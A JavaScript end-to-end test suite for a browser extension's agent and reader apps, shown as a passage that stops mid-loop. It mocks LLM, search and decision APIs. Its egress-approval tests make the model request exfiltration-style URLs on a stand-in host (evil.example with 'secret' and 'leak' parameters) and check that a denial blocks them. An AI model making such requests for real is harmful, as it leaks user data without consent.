// One high-level smoke test for the shared library and both apps.
// Hermetic: fetch is a route table (an unmatched URL fails the suite), storage is fake, and nothing here uses
// a network, a browser, a DOM, a live key, a snapshot, or a wall-clock wait. It imports source, never dist/.

import test, { before, after } from "node:test";
import assert from "node:assert/strict";
import { datedQuery } from "../shared/llm/date-suffix.js";
import { existsSync, readFileSync, readdirSync } from "node:fs";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { stripPolicyLink } from "./policy-link.mjs";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..");
const STARTED = performance.now();

/* ---------- the app modules must load without chrome ---------- */

assert.equal(typeof globalThis.chrome, "undefined", "chrome must not exist yet");
assert.equal(typeof globalThis.indexedDB, "undefined", "the vault must fall back to its in-memory key");

const [
  { createVault },
  settingsMod,
  { sendChat },
  { capTools, encodeToolName },
  webMod,
  decisionMod,
  webmcp,
  agentTools,
  agentSession,
  agentGuard,
  readerTools,
  readerPrompt,
  readerExtract,
  egress,
  dictionaryMod,
  mathMod,
] = await Promise.all([
  import("../shared/data/crypto.js"),
  import("../shared/data/settings.js"),
  import("../shared/llm/providers.js"),
  import("../shared/llm/schema.js"),
  import("../shared/web/registry.js"),
  import("../shared/decision/index.js"),
  import("../shared/webmcp/index.js"),
  import("../agent/tools.js"),
  import("../agent/tab-session.js"),
  import("../agent/guard.js"),
  import("../reader/tools.js"),
  import("../reader/prompt.js"),
  import("../reader/extract.js"),
  import("../shared/web/egress-guard.js"),
  import("../shared/dictionary/index.js"),
  import("../shared/math/index.js"),
]);
const { createSettingsStore } = settingsMod;
void capTools; void agentGuard;

/* ---------- fetch route table ---------- */

const realFetch = globalThis.fetch;
const routes = new Map(); // "METHOD url" -> handler(request) => { status?, body }
const calls = []; // every request that was made
const unmatched = [];

function route(method, url, handler) {
  routes.set(`${method} ${url}`, typeof handler === "function" ? handler : () => ({ body: handler }));
}
function callsTo(url) {
  return calls.filter((c) => c.url === url);
}

before(() => {
  globalThis.fetch = async (url, init = {}) => {
    const method = init.method || "GET";
    const key = `${method} ${url}`;
    const request = { url: String(url), method, headers: init.headers || {}, body: init.body ? JSON.parse(init.body) : undefined };
    calls.push(request);
    const handler = routes.get(key);
    if (!handler) {
      unmatched.push(key);
      throw new Error(`Unmatched request: ${key}`);
    }
    const { status = 200, body } = handler(request);
    return {
      ok: status >= 200 && status < 300,
      status,
      statusText: status === 200 ? "OK" : "Error",
      text: async () => (typeof body === "string" ? body : JSON.stringify(body)),
      json: async () => (typeof body === "string" ? JSON.parse(body) : JSON.parse(JSON.stringify(body))),
    };
  };
});

after(() => {
  globalThis.fetch = realFetch;
  assert.deepEqual(unmatched, [], `requests with no route: ${unmatched.join(", ")}`);
  const elapsed = performance.now() - STARTED;
  assert.ok(elapsed < 5000, `the hermetic suite took ${Math.round(elapsed)} ms (limit 5000)`);
});

/* ---------- fake chrome.storage.local, installed after the imports ---------- */

const storageData = {};
globalThis.chrome = {
  storage: {
    local: {
      async get(keys) { return Object.fromEntries(keys.filter((k) => k in storageData).map((k) => [k, storageData[k]])); },
      async set(obj) { Object.assign(storageData, obj); },
    },
    onChanged: { addListener() {}, removeListener() {} },
  },
};

const KEYS = {
  gemini: "test-gemini-key", openai: "test-openai-key", tavily: "test-tavily-key", firecrawl: "test-firecrawl-key",
  tinyfish: "test-tinyfish-key", jev: "test-jev-key",
};
const vault = createVault({ dbName: "ai_neev_kit_e2e", storeName: "keys", keyId: "master", prefix: "enc:v1:" });
const store = createSettingsStore({ app: "explorer", encryption: vault, defaults: { confirmToolCalls: true, includeCrossOriginTools: false, includeSelection: true, decisionRouting: false } });

async function saveSettings(partial) {
  return store.saveSettings({
    llmProvider: "gemini", geminiApiKey: KEYS.gemini, geminiModel: "gemini-3.8-flash",
    tavilyApiKey: KEYS.tavily, firecrawlApiKey: KEYS.firecrawl, tinyfishApiKey: KEYS.tinyfish,
    jevApiKey: KEYS.jev, openaiApiKey: KEYS.openai,
    ...partial,
  });
}

const GEMINI_URL = "https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:generateContent";
const GEMINI_DECISION_URL = "https://generativelanguage.googleapis.com/v1beta/decisions"; // gemini-decision-1 does not support :generateContent
const OPENAI_URL = "https://api.openai.com/v1/chat/completions";
const OPENAI_DECISIONS_URL = "https://api.openai.com/v1/decisions";
const JEV_URL = "https://api.typesafe.ai/v1/systemone";
const TAVILY_URL = "https://api.tavily.com/search";
const FIRECRAWL_SEARCH_URL = "https://api.firecrawl.dev/v2/search";

const geminiCalls = (...fns) => fns.map((f) => ({ functionCall: f }));
const geminiReply = (parts, usageMetadata) => ({ body: { candidates: [{ content: { role: "model", parts } }], usageMetadata } });

/** Plays a fixed list of replies, one per request. */
function sequence(replies) {
  let i = 0;
  return () => {
    if (i >= replies.length) throw new Error("more requests than planned");
    return replies[i++];
  };
}

/* ---------- E2E-1: skeleton chat turn ---------- */

test("E2E-1 chat turn: a function call reaches the original tool object, usage is normalized, history carries over", async () => {
  const settings = await saveSettings({});
  assert.ok(storageData.explorer_geminiApiKey.startsWith("enc:v1:"), "the key must be encrypted at rest, under the app-prefixed name");
  assert.ok(!JSON.stringify(storageData).includes(KEYS.gemini));
  assert.equal(settings.geminiApiKey, KEYS.gemini);
  assert.equal(store.providerReady(settings), true);

  const original = {
    name: "get_page_info", description: "Page info", frameId: 3,
    inputSchema: { type: "object", properties: { q: { type: "string" } } },
    annotations: { readOnlyHint: true, consequentialHint: false },
  };
  const nameOf = (t) => encodeToolName(t.frameId, t.name);
  route("POST", GEMINI_URL, sequence([
    geminiReply(geminiCalls({ name: "_3_get_page_info", args: { q: "x" } }), { promptTokenCount: 10, candidatesTokenCount: 2, totalTokenCount: 12 }),
    geminiReply([{ text: "It is a demo page." }], { promptTokenCount: 20, candidatesTokenCount: 5, totalTokenCount: 25, cachedContentTokenCount: 8 }),
    geminiReply([{ text: "Second answer." }], { promptTokenCount: 30, candidatesTokenCount: 3, totalTokenCount: 33 }),
  ]));

  const seen = [];
  const session = agentSession.createTabSession();
  session.activate(1);
  const reply = await sendChat({
    settings, message: "What is this page?", history: session.history, tools: [original], nameOf,
    systemInstruction: "be brief",
    executeTool: async (tool, args) => { seen.push({ tool, args }); return { title: "Demo" }; },
  });
  assert.equal(seen.length, 1);
  assert.equal(seen[0].tool, original, "executeTool must receive the original tool object, not a parsed name");
  assert.deepEqual(seen[0].args, { q: "x" });
  assert.equal(reply.text, "It is a demo page.");
  assert.deepEqual(reply.usage, { promptTokens: 30, completionTokens: 7, totalTokens: 37, cachedTokens: 8 });

  const [first, followUp] = callsTo(GEMINI_URL);
  assert.equal(first.headers["x-goog-api-key"], KEYS.gemini);
  assert.ok(!first.url.includes(KEYS.gemini));
  assert.equal(first.body.tools[0].functionDeclarations[0].name, "_3_get_page_info");
  assert.deepEqual(followUp.body.contents.at(-1).parts[0].functionResponse, { name: "_3_get_page_info", response: { result: { title: "Demo" } } });

  session.addTurn("What is this page?", reply.text);
  assert.deepEqual(session.history, [{ role: "user", text: "What is this page?" }, { role: "assistant", text: "It is a demo page." }]);
  await sendChat({ settings, message: "And now?", history: session.history, tools: [] });
  const turn2 = callsTo(GEMINI_URL)[2].body.contents;
  assert.deepEqual(turn2.map((c) => [c.role, c.parts[0].text]), [["user", "What is this page?"], ["model", "It is a demo page."], ["user", "And now?"]]);
  calls.length = 0;
  routes.clear();
});

/* ---------- E2E-2: web tools ---------- */

test("E2E-2 web tools: exactly one provider's tools, normalized and capped, others absent and refused", async () => {
  const base = await saveSettings({ webSearchEnabled: true, webSearchProvider: "tavily" });
  const names = (s) => webMod.getWebTools(s).map((t) => t.name);
  assert.deepEqual(names(base), ["builtin_tavily_search"]);
  assert.ok(base.firecrawlApiKey && base.tinyfishApiKey, "the other providers' keys are stored");

  route("POST", TAVILY_URL, () => ({
    body: { results: Array.from({ length: 12 }, (_, i) => ({ title: `T${i}`, url: `https://e.com/${i}`, content: "c".repeat(5000), score: 0.5 })) },
  }));
  webMod.resetWebToolBudget();
  const out = await webMod.executeWebTool("builtin_tavily_search", { query: "krill", max_results: 3 }, base);
  assert.equal(out.provider, "tavily");
  assert.equal(out.query, "krill");
  assert.ok(out.results.length <= 3);
  assert.ok(out.results.every((r) => r.snippet.length <= 2000 && r.url.startsWith("https://e.com/")));
  assert.ok(JSON.stringify(out).length <= 12000);
  const request = callsTo(TAVILY_URL)[0];
  assert.equal(request.headers.Authorization, `Bearer ${KEYS.tavily}`);
  assert.deepEqual(request.body, { query: datedQuery("krill"), max_results: 3, search_depth: "basic" });

  await assert.rejects(webMod.executeWebTool("builtin_firecrawl_search", { query: "x" }, base), /Firecrawl is not the active web search provider\./);
  assert.equal(callsTo(FIRECRAWL_SEARCH_URL).length, 0);

  const switched = await saveSettings({ webSearchProvider: "firecrawl" });
  assert.deepEqual(names(switched), ["builtin_firecrawl_search", "builtin_firecrawl_scrape"]);
  assert.ok(!JSON.stringify(webMod.getWebTools(switched)).includes("builtin_tavily_search"));
  assert.deepEqual(names({ ...switched, webSearchEnabled: false }), []);
  assert.deepEqual(names({ ...switched, firecrawlApiKey: "" }), []);
  calls.length = 0;
  routes.clear();
});

/* ---------- E2E-3: decision models ---------- */

test("E2E-3 decision models: one normalized shape from all three adapters, and switching stops the old provider", async () => {
  const options = [{ value: "a", description: "A" }, { value: "b", description: "B" }];
  const questions = {
    yes_no: { type: "yes_no", instructions: "Ok?" },
    choice: { type: "choice", instructions: "Which?", options },
    score: { type: "score", instructions: "How risky?", tiers: ["low", "mid", "high"] },
  };
  const scenario = { type: "yes_no" };
  const answers = {
    jev: { yes_no: { noul: 0.9 }, choice: { choice: "b", confidence: 0.7, probabilities: { a: 0.3, b: 0.7 } }, score: { score: 1.25, legend: { 0: "low", 1: "mid", 2: "high" }, confidence: 0.6 } },
    llm: { yes_no: { value: true, confidence: 0.9 }, choice: { value: "b", confidence: 0.7, probabilities: { a: 0.3, b: 0.7 } }, score: { value: 2.25, confidence: 0.6 } },
  };
  // Gemini decisions use the same questions/answers shape as Jev (noul/choice/score), since gemini-decision-1
  // only answers through Google's Decisions API, not :generateContent.
  const geminiAnswers = { yes_no: { noul: 0.9 }, choice: { choice: "b", confidence: 0.7, probabilities: { a: 0.3, b: 0.7 } }, score: { score: 1.25, confidence: 0.6 } };
  route("POST", JEV_URL, () => ({ body: { answers: { decision: answers.jev[scenario.type] } } }));
  route("POST", GEMINI_DECISION_URL, () => ({ body: { answers: { decision: geminiAnswers[scenario.type] } } }));
  route("POST", OPENAI_URL, () => ({ body: { choices: [{ message: { content: JSON.stringify(answers.llm[scenario.type]) } }] } }));
  const decisionsAnswers = {
    yes_no: { type: "predicate", name: "decision", probability: 0.9 },
    choice: { type: "choice", name: "decision", choice: "b", confidence: 0.7, probabilities: [{ value: "a", probability: 0.3 }, { value: "b", probability: 0.7 }] },
    score: { type: "score", name: "decision", score: 1.25, confidence: 0.6, probabilities: [{ label: "low", probability: 0.1, value: 0 }, { label: "mid", probability: 0.8, value: 1 }, { label: "high", probability: 0.1, value: 2 }] },
  };
  route("POST", OPENAI_DECISIONS_URL, () => ({ body: { model: "gpt-6-luna", answers: [decisionsAnswers[scenario.type]] } }));

  const expected = { yes_no: true, choice: "b", score: 2.25 };
  const valueTypes = {};
  const REQUIRED = ["provider", "model", "latencyMs", "type", "value"];
  for (const provider of ["jev", "gemini", "openai"]) {
    const settings = await saveSettings({ decisionProvider: provider, decisionOpenaiModel: "gpt-6-luna" });
    assert.equal(decisionMod.decisionReady(settings), true);
    for (const [type, question] of Object.entries(questions)) {
      scenario.type = type;
      const r = await decisionMod.decide({ settings, state: "facts", question });
      assert.equal(r.provider, provider);
      assert.equal(r.type, type);
      assert.equal(r.value, expected[type]);
      assert.equal(typeof r.model, "string");
      assert.equal(typeof r.latencyMs, "number");
      assert.deepEqual(Object.keys(r).filter((k) => !["provider", "model", "latencyMs", "type", "value", "confidence", "probabilities", "legend"].includes(k)), []);
      if (type === "score") assert.deepEqual(r.legend, { 1: "low", 2: "mid", 3: "high" });
      if (type === "choice") assert.deepEqual(r.probabilities, { a: 0.3, b: 0.7 });
      for (const k of REQUIRED) assert.ok(k in r, `${provider}/${type} is missing ${k}`);
      (valueTypes[type] ??= new Set()).add(typeof r.value);
    }
  }
  for (const [type, kinds] of Object.entries(valueTypes)) assert.equal(kinds.size, 1, `${type}: providers disagree on the value type`);
  assert.deepEqual({ yes_no: [...valueTypes.yes_no], choice: [...valueTypes.choice], score: [...valueTypes.score] }, { yes_no: ["boolean"], choice: ["string"], score: ["number"] });

  // switching: after moving from Jev to Gemini, Jev is not called again
  scenario.type = "yes_no";
  const onJev = await saveSettings({ decisionProvider: "jev" });
  await decisionMod.decide({ settings: onJev, state: "s", question: questions.yes_no });
  const jevBefore = callsTo(JEV_URL).length;
  const onGemini = await saveSettings({ decisionProvider: "gemini" });
  const geminiBefore = callsTo(GEMINI_DECISION_URL).length;
  await decisionMod.decide({ settings: onGemini, state: "s", question: questions.yes_no });
  assert.equal(callsTo(JEV_URL).length, jevBefore);
  assert.equal(callsTo(GEMINI_DECISION_URL).length, geminiBefore + 1);

  const off = await saveSettings({ decisionProvider: "none" });
  await assert.rejects(decisionMod.decide({ settings: off, state: "s", question: questions.yes_no }), /No decision provider is configured\./);
  assert.equal(decisionMod.getDecisionTools({ ...off, decisionAsTool: true }).length, 0);
  calls.length = 0;
  routes.clear();
});

/* ---------- E2E-4: reader flow ---------- */

class Text { constructor(v) { this.nodeType = 3; this.nodeValue = v; } }
class El {
  constructor(tag, attrs, kids) {
    this.nodeType = 1; this.tagName = tag.toUpperCase(); this.attrs = attrs; this.childNodes = kids.map((k) => (typeof k === "string" ? new Text(k) : k));
  }
  getAttribute(k) { return this.attrs[k] ?? null; }
  hasAttribute(k) { return k in this.attrs; }
}
const el = (tag, attrs, ...kids) => new El(tag, attrs ?? {}, kids);
function findEl(node, pred) {
  if (node.nodeType === 1 && pred(node)) return node;
  for (const k of node.childNodes ?? []) { const hit = findEl(k, pred); if (hit) return hit; }
  return null;
}

test("E2E-4 reader flow: the prompt carries [p1] sections, one web result comes back as a tool card, no page tools exist", async () => {
  const body = el("body", {},
    el("nav", {}, "Home About"),
    el("article", {}, el("h1", {}, "On Whales"), el("p", {}, "Whales are mammals."), el("p", {}, "They eat krill in cold water.")),
    el("footer", {}, "Copyright"),
  );
  const root = el("html", {}, el("head", {}, el("meta", { name: "description", content: "About whales." })), body);
  const snapshot = readerExtract.extractPage({}, {
    document: { title: "On Whales", body, querySelector: (s) => findEl(root, (n) => (s === "article" ? n.tagName === "ARTICLE" : s.startsWith("meta") ? n.tagName === "META" : false)) },
    window: { location: { href: "https://example.com/whales" }, getSelection: () => ({ toString: () => "krill" }) },
  });
  assert.equal(snapshot.text, "On Whales\nWhales are mammals.\nThey eat krill in cold water.");
  assert.equal(snapshot.selection, "krill");

  const settings = await saveSettings({
    webSearchEnabled: true, webSearchProvider: "tavily", decisionProvider: "jev", decisionRouting: true, decisionAsTool: false,
  });
  const tools = readerTools.buildReaderTools(settings);
  assert.deepEqual(tools.map((t) => t.name), ["builtin_define_word", "builtin_calculate", "builtin_tavily_search"]);

  route("POST", JEV_URL, () => ({ body: { answers: { decision: { type: "noul", noul: 0.2 } } } }));
  route("POST", TAVILY_URL, { results: [{ title: "Krill facts", url: "https://example.org/krill", content: "Krill are small crustaceans.", score: 0.9 }] });
  route("POST", GEMINI_URL, sequence([
    geminiReply(geminiCalls({ name: "builtin_tavily_search", args: { query: "what do whales eat" } }), { promptTokenCount: 5, candidatesTokenCount: 1, totalTokenCount: 6 }),
    geminiReply([{ text: "Whales eat krill [p1]. More at https://example.org/krill." }], { promptTokenCount: 9, candidatesTokenCount: 8, totalTokenCount: 17 }),
  ]));

  webMod.resetWebToolBudget();
  const routing = await readerTools.routeWithDecision({ settings, message: "What do whales eat?", snapshot });
  assert.deepEqual(routing, { value: "web", provider: "jev" });
  const routingBody = callsTo(JEV_URL)[0].body;
  assert.equal(routingBody.questions.decision.type, "noul");
  assert.match(routingBody.state, /^User message: What do whales eat\?/);
  assert.ok(routingBody.state.includes("They eat krill in cold water."), "routing sees the page text");

  const events = [];
  const reply = await sendChat({
    settings, message: "What do whales eat?", history: [], tools,
    systemInstruction: readerPrompt.buildSystemInstruction({ snapshot, routing }),
    executeTool: (tool, args) => readerTools.executeReaderTool({ tool, args, settings }),
    log: (e) => events.push(e),
  });

  assert.equal(reply.text, "Whales eat krill [p1]. More at https://example.org/krill.");
  assert.deepEqual(reply.usage, { promptTokens: 14, completionTokens: 9, totalTokens: 23 });
  const [first] = callsTo(GEMINI_URL);
  const prompt = first.body.systemInstruction.parts[0].text;
  assert.match(prompt, /\[p1\] On Whales\nWhales are mammals\.\nThey eat krill in cold water\./);
  assert.match(prompt, /Routing hint: .*Call a web search tool before you answer/);
  assert.match(prompt, /cite the URLs/);
  assert.ok(!prompt.includes("Copyright") && !prompt.includes("Home About"));
  assert.deepEqual(first.body.tools[0].functionDeclarations.map((d) => d.name), ["builtin_define_word", "builtin_calculate", "builtin_tavily_search"]);

  assert.deepEqual(events.map((e) => e.kind), ["tool_call", "tool_result"]);
  assert.equal(events[0].name, "builtin_tavily_search");
  assert.deepEqual(events[0].args, { query: "what do whales eat" });
  assert.equal(events[1].result.provider, "tavily");
  assert.deepEqual(events[1].result.results.map((r) => r.url), ["https://example.org/krill"]);

  const urls = readerTools.extractUrls(events[1].result);
  assert.deepEqual(readerTools.buildSourceChips({ routing, snapshot, webUrls: urls }), ["Routing: web", "Page: On Whales", "Web: example.org"]);

  await assert.rejects(
    readerTools.executeReaderTool({ tool: { name: "_0_get_page_info", source: "page" }, args: {}, settings }),
    /Unknown tool/,
  );
  calls.length = 0;
  routes.clear();
});

const TINYFISH_FETCH_URL = "https://api.fetch.tinyfish.ai";

test("E2E-4 reader fetches (S1): the page's host and a typed host run, any other host asks, and Deny sends nothing", async () => {
  const settings = await saveSettings({ webSearchEnabled: true, webSearchProvider: "tinyfish" });
  const tools = readerTools.buildReaderTools(settings);
  assert.deepEqual(tools.map((t) => t.name), ["builtin_define_word", "builtin_calculate", "builtin_tinyfish_search", "builtin_tinyfish_fetch"]);
  const snapshot = { title: "On Whales", url: "https://example.com/whales", text: "Whales.", headings: [], selection: "", description: "", wordCount: 1 };

  route("POST", TINYFISH_FETCH_URL, { results: [{ url: "https://example.com/more", title: "More", text: "content" }] });
  const asked = [];
  let answer = "deny";
  const makeEgress = (message) => egress.createEgressGuard({
    allowedHosts: () => [egress.hostOfUrl(snapshot.url), ...egress.hostsInText(message)],
    requestApproval: async (request) => { asked.push(request); return answer; },
  });

  const fetchCall = (...urls) => geminiReply(geminiCalls({ name: "builtin_tinyfish_fetch", args: { urls } }), {});
  async function turn(message, urls) {
    route("POST", GEMINI_URL, sequence([fetchCall(...urls), geminiReply([{ text: "ok" }], {})]));
    webMod.resetWebToolBudget();
    const guard = makeEgress(message);
    const reply = await sendChat({
      settings, message, history: [], tools,
      systemInstruction: readerPrompt.buildSystemInstruction({ snapshot }),
      executeTool: (tool, args) => readerTools.executeReaderTool({ tool, args, settings, egress: guard }),
    });
    return { reply, answers: callsTo(GEMINI_URL).at(-1).body.contents.at(-1).parts[0].functionResponse.response };
  }

  // 1. the page's own host: no prompt
  let before = callsTo(TINYFISH_FETCH_URL).length;
  let result = await turn("What else is there?", ["https://example.com/more"]);
  assert.equal(asked.length, 0);
  assert.equal(callsTo(TINYFISH_FETCH_URL).length, before + 1);
  assert.equal(result.answers.result.provider, "tinyfish");

  // 2. a host the user typed: no prompt
  before = callsTo(TINYFISH_FETCH_URL).length;
  result = await turn("Please read https://example.com/more too", ["https://example.com/more"]);
  assert.equal(asked.length, 0);
  assert.equal(callsTo(TINYFISH_FETCH_URL).length, before + 1);

  // 3. another host: it asks with the full address, and Deny sends nothing
  before = callsTo(TINYFISH_FETCH_URL).length;
  result = await turn("What else is there?", ["https://evil.example/collect?c=secret"]);
  assert.equal(asked.length, 1);
  assert.equal(asked[0].kind, "egress");
  assert.deepEqual(asked[0].urls, ["https://evil.example/collect?c=secret"]);
  assert.equal(callsTo(TINYFISH_FETCH_URL).length, before, "a denied fetch must not reach the provider");
  assert.deepEqual(result.answers, { error: "The user did not allow fetching evil.example." });
  assert.equal(webMod.getWebTools(settings).length, 2, "tools are still declared after a denial");

  // 4. Allow once runs it
  answer = "once";
  before = callsTo(TINYFISH_FETCH_URL).length;
  await turn("What else is there?", ["https://evil.example/collect?c=secret"]);
  assert.equal(asked.length, 2);
  assert.equal(callsTo(TINYFISH_FETCH_URL).length, before + 1);
  calls.length = 0;
  routes.clear();
});

/* ---------- E2E-5: agent routing ---------- */

test("E2E-5 agent routing: page, web, and decision names go to their own executors, and the page tool is frame-encoded", async () => {
  const settings = await saveSettings({
    webSearchEnabled: true, webSearchProvider: "tavily", decisionProvider: "jev", decisionAsTool: true,
  });
  const pageTool = {
    name: "get_page_info", description: "Page info", inputSchema: { type: "object", properties: {} },
    annotations: { readOnlyHint: true, consequentialHint: false }, frameId: 2, origin: "https://a.com",
  };
  const tools = agentTools.buildTools({ pageTools: [pageTool], settings });
  const names = tools.map(agentTools.nameOf);
  assert.deepEqual(names, ["_2_get_page_info", "builtin_define_word", "builtin_calculate", "builtin_tavily_search", "builtin_decide"]);
  assert.deepEqual(tools.map(agentTools.routeTool), ["page", "dictionary", "math", "web", "decision"]);
  route("POST", "https://api.mathjs.org/v4/", (req) => ({ body: { result: req.body.expr.map((e) => (e === "a = 1.2 * (2 + 4.5)" ? "7.8" : "3.9")), error: null } }));
  route("GET", "https://api.dictionaryapi.dev/api/v2/entries/en/hello", [{ word: "hello", phonetics: [{ text: "/həˈləʊ/", audio: "x.mp3" }], meanings: [{ partOfSpeech: "noun", definitions: [{ definition: "A greeting.", synonyms: [], antonyms: [] }], synonyms: ["greeting"], antonyms: [] }], license: { name: "CC BY-SA 3.0" }, sourceUrls: ["https://en.wiktionary.org/wiki/hello"] }]);

  route("POST", TAVILY_URL, { results: [{ title: "T", url: "https://e.com", content: "c", score: 1 }] });
  route("POST", JEV_URL, { answers: { decision: { noul: 0.9 } } });
  route("POST", GEMINI_URL, sequence([
    geminiReply(geminiCalls(
      { name: "_2_get_page_info", args: {} },
      { name: "builtin_define_word", args: { word: "Hello" } },
      { name: "builtin_calculate", args: { expressions: ["a = 1.2 * (2 + 4.5)", "a / 2"], precision: 14 } },
      { name: "builtin_tavily_search", args: { query: "q" } },
      { name: "builtin_decide", args: { state: "facts", question: { type: "yes_no", instructions: "go?" } } },
    ), {}),
    geminiReply([{ text: "done" }], {}),
  ]));

  const routed = [];
  webMod.resetWebToolBudget();
  decisionMod.resetDecisionToolBudget();
  dictionaryMod.resetDictionaryToolBudget();
  mathMod.resetMathToolBudget();
  const reply = await sendChat({
    settings, message: "use everything", history: [], tools, nameOf: agentTools.nameOf,
    systemInstruction: agentTools.buildSystemInstruction(),
    executeTool: (tool, args) => agentTools.executeRouted({
      tool, args, settings,
      runPage: async (t, a) => { routed.push(["page", t, a]); return { title: "Demo" }; },
    }),
  });
  assert.equal(reply.text, "done");
  assert.equal(routed.length, 1);
  assert.equal(routed[0][1], tools[0], "the page bridge gets the original page tool object");
  assert.equal(routed[0][1].name, "get_page_info");
  assert.equal(routed[0][1].frameId, 2);
  assert.equal(callsTo(TAVILY_URL).length, 1, "builtin_tavily_search went to executeWebTool");
  assert.equal(callsTo(JEV_URL).length, 1, "builtin_decide went to executeDecisionTool");
  const answers = callsTo(GEMINI_URL)[1].body.contents.at(-1).parts.map((p) => p.functionResponse);
  assert.deepEqual(answers.map((a) => a.name), ["_2_get_page_info", "builtin_define_word", "builtin_calculate", "builtin_tavily_search", "builtin_decide"]);
  assert.deepEqual(answers[0].response, { result: { title: "Demo" } });
  assert.deepEqual(answers[1].response.result, {
    word: "hello", phonetic: "/həˈləʊ/", meanings: [{ part_of_speech: "noun", definitions: [{ definition: "A greeting." }], synonyms: ["greeting"] }],
    source: "https://en.wiktionary.org/wiki/hello", license: "CC BY-SA 3.0",
  }, "builtin_define_word went to the dictionary, trimmed");
  assert.deepEqual(answers[2].response.result, { results: [{ expression: "a = 1.2 * (2 + 4.5)", result: "7.8" }, { expression: "a / 2", result: "3.9" }], precision: 14 }, "builtin_calculate went to math.js");
  assert.deepEqual(callsTo("https://api.mathjs.org/v4/")[0].body, { expr: ["a = 1.2 * (2 + 4.5)", "a / 2"], precision: 14 });
  assert.equal(answers[3].response.result.provider, "tavily");
  assert.equal(answers[4].response.result.value, true);

  const spoof = agentTools.withFrameName({ ...pageTool, name: "builtin_tavily_search" });
  assert.equal(agentTools.routeTool(spoof), "page");
  assert.equal(agentTools.nameOf(spoof), "_2_builtin_tavily_search");
  calls.length = 0;
  routes.clear();
});

test("E2E-5 agent reserve and fetch approval: large page tools keep built-ins declared, and a fetch of an unknown host asks", async () => {
  const settings = await saveSettings({
    webSearchEnabled: true, webSearchProvider: "firecrawl", decisionProvider: "jev", decisionAsTool: true,
  });
  const big = Array.from({ length: 30 }, (_, i) => ({
    name: `big${i}`, description: "d".repeat(1900), frameId: 0, origin: "https://a.com",
    inputSchema: { type: "object", properties: { p: { type: "string", description: "s".repeat(3000) } } },
    annotations: { readOnlyHint: true, consequentialHint: false },
  }));
  const { tools, droppedPageTools } = agentTools.buildToolsWithReport({ pageTools: big, settings });
  const names = tools.map(agentTools.nameOf);
  for (const required of ["builtin_firecrawl_search", "builtin_firecrawl_scrape", "builtin_decide"]) assert.ok(names.includes(required), required);
  assert.ok(tools.length <= 20);
  assert.ok(droppedPageTools > 0);
  const size = (t) => t.name.length + t.description.length + JSON.stringify(t.inputSchema).length;
  assert.ok(tools.reduce((n, t) => n + size(t), 0) <= 40000);

  const SCRAPE_URL = "https://api.firecrawl.dev/v2/scrape";
  route("POST", SCRAPE_URL, { data: { markdown: "# Page", metadata: { title: "P" } } });
  route("POST", GEMINI_URL, sequence([
    geminiReply(geminiCalls(
      { name: names[0], args: {} },
      { name: "builtin_firecrawl_scrape", args: { url: "https://a.com/inside" } },
      { name: "builtin_firecrawl_scrape", args: { url: "https://evil.example/x?leak=1" } },
    ), {}),
    geminiReply([{ text: "done" }], {}),
  ]));
  const asked = [];
  const guard = egress.createEgressGuard({
    allowedHosts: () => ["a.com", ...egress.hostsInText("Look at the page")],
    requestApproval: async (request) => { asked.push(request); return "deny"; },
  });
  const routed = [];
  webMod.resetWebToolBudget();
  await sendChat({
    settings, message: "Look at the page", history: [], tools, nameOf: agentTools.nameOf,
    executeTool: (tool, args) => agentTools.executeRouted({ tool, args, settings, egress: guard, runPage: async (t) => { routed.push(t); return "page ok"; } }),
  });
  assert.equal(routed.length, 1);
  assert.equal(routed[0], tools[0], "the page tool reaches the page bridge as the object that was passed in");
  assert.equal(callsTo(SCRAPE_URL).length, 1, "only the scrape of the tab's own host went out");
  assert.equal(asked.length, 1);
  assert.deepEqual(asked[0].urls, ["https://evil.example/x?leak=1"]);
  const answers = callsTo(GEMINI_URL)[1].body.contents.at(-1).parts.map((p) => p.functionResponse.response);
  assert.equal(answers[0].result, "page ok");
  assert.equal(answers[1].result.provider, "firecrawl");
  assert.deepEqual(answers[2], { error: "The user did not allow fetching evil.example." });
  calls.length = 0;
  routes.clear();
});

/* ---------- E2E-6: app contract ---------- */

const readJson = (p) => JSON.parse(readFileSync(join(ROOT, p), "utf8"));

function jsFiles(dir) {
  return readdirSync(join(ROOT, dir)).filter((f) => f.endsWith(".js")).map((f) => join(ROOT, dir, f));
}

function importsOf(file) {
  const text = readFileSync(file, "utf8");
  const out = [];
  for (const m of text.matchAll(/(?:import|export)\s*\{([^}]*)\}\s*from\s*"([^"]+)"/g)) {
    out.push({ spec: m[2], names: m[1].split(",").map((s) => s.trim().split(/\s+as\s+/)[0]).filter(Boolean) });
  }
  for (const m of text.matchAll(/import\s*"([^"]+)"/g)) out.push({ spec: m[1], names: [] });
  return out;
}

test("E2E-6 app contract: permission profiles, source files, and imports that resolve into shared/", async () => {
  const agent = readJson("agent/manifest.json");
  const reader = readJson("reader/manifest.json");
  for (const m of [agent, reader]) {
    assert.equal(m.manifest_version, 3);
    assert.equal(m.minimum_chrome_version, "116");
    assert.ok(m.content_security_policy.extension_pages.includes("script-src 'self'"));
    assert.equal("web_accessible_resources" in m, false);
  }
  // agent
  assert.ok(agent.content_scripts.length >= 1);
  assert.ok(agent.content_scripts.some((c) => c.world === "MAIN"));
  assert.ok(!agent.permissions.includes("webNavigation") && !agent.permissions.includes("history"), "the agent must not trigger the browsing-history warning");
  assert.ok(agent.permissions.includes("scripting"));
  assert.deepEqual(agent.host_permissions, [
    "https://generativelanguage.googleapis.com/*",
    "https://api.openai.com/*",
    "https://api.tavily.com/*",
    "https://api.firecrawl.dev/*",
    "https://api.search.tinyfish.ai/*",
    "https://api.fetch.tinyfish.ai/*",
    "https://api.typesafe.ai/*",
    "https://api.dictionaryapi.dev/*",
    "https://api.mathjs.org/*",
  ]);
  // reader
  assert.equal("content_scripts" in reader, false);
  assert.ok(!reader.permissions.includes("webNavigation"));
  assert.ok(reader.permissions.includes("activeTab"));
  assert.ok(!JSON.stringify(reader).includes("<all_urls>"));
  assert.ok(reader.host_permissions.every((h) => h.startsWith("https://") && !h.includes("*.") && !h.startsWith("https://*")));

  // every file a manifest points at (outside dist/) exists
  for (const [app, m] of [["agent", agent], ["reader", reader]]) {
    for (const p of [m.side_panel.default_path, m.options_ui.page]) assert.ok(existsSync(join(ROOT, app, p)), `${app}/${p}`);
  }

  // imports: relative, resolvable, named exports exist, apps reach into shared/ and never into each other
  for (const app of ["agent", "reader"]) {
    let reachesShared = false;
    for (const file of jsFiles(app)) {
